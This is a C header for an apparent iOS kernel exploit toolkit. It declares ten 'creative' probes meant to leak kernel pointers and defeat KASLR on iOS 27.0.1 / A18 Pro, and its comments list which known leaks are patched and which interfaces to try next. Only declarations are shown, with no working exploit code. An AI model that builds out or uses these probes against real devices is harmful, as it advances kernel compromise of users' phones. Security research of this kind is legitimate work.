#ifndef CREATIVE_PROBES_H
#define CREATIVE_PROBES_H

#include <stdint.h>
#include <stdbool.h>

// ============================================================
//  Creative KASLR Probes — iOS 27.0.1 / A18 Pro
//
//  All classic info leaks are dead on this build:
//    - mach_port_kobject → addr=0x0
//    - task_info(TASK_DYLD_INFO) → userspace only
//    - IORegistry properties → 0 kernel pointers
//    - Port space scan → all zeroed
//    - IOSurface props → 0 kernel pointers
//
//  These probes target less-explored kernel interfaces that
//  historically received less sanitization attention. Each
//  probe is non-destructive (no panics).
//
//  Probes (in priority order):
//    1. Shared region slide → kernel slide correlation
//    2. thread_info(THREAD_IDENTIFIER_INFO) thread_handle
//    3. proc_pidinfo multi-flavor scan
//    4. IOSurface Mach port context leak
//    5. Mach exception message fields
//    6. kqueue/kevent extended data scan
//    7. vm_region_recurse_64 object info
//    8. mach_port_get_context on well-known ports
//    9. sysctl kern.* info leaks
//   10. os_log kernel state (CVE-2026-28987 variant)
// ============================================================

#define CREATIVE_LOG_SIZE  16384
#define MAX_CREATIVE_LEAKS 32

typedef struct {
    uint64_t value;
    char     source[80];
    uint8_t  confidence;  // 0=definite, 1=probable, 2=heuristic
} creative_leak_t;

typedef struct {
    bool     kaslr_defeated;
    uint64_t kernel_slide;
    uint64_t kernel_base;

    int      probes_run;
    int      probes_with_data;
    int      leak_count;
    creative_leak_t leaks[MAX_CREATIVE_LEAKS];

    uint64_t shared_cache_slide;
    bool     shared_cache_slide_found;

    int      logbuf_len;
    char     logbuf[CREATIVE_LOG_SIZE];
} creative_kaslr_result_t;

// Run all creative KASLR probes. Returns true if kernel slide found.
bool kaslr_probe_creative(creative_kaslr_result_t *result);

// Individual probes (can be called standalone for testing):
bool creative_probe_shared_region(creative_kaslr_result_t *r);
bool creative_probe_thread_id_info(creative_kaslr_result_t *r);
bool creative_probe_proc_pidinfo(creative_kaslr_result_t *r);
bool creative_probe_iosurface_port(creative_kaslr_result_t *r);
bool creative_probe_mach_exception(creative_kaslr_result_t *r);
bool creative_probe_kqueue(creative_kaslr_result_t *r);
bool creative_probe_vm_region(creative_kaslr_result_t *r);
bool creative_probe_port_context(creative_kaslr_result_t *r);
bool creative_probe_sysctl(creative_kaslr_result_t *r);
bool creative_probe_log_state(creative_kaslr_result_t *r);

#endif
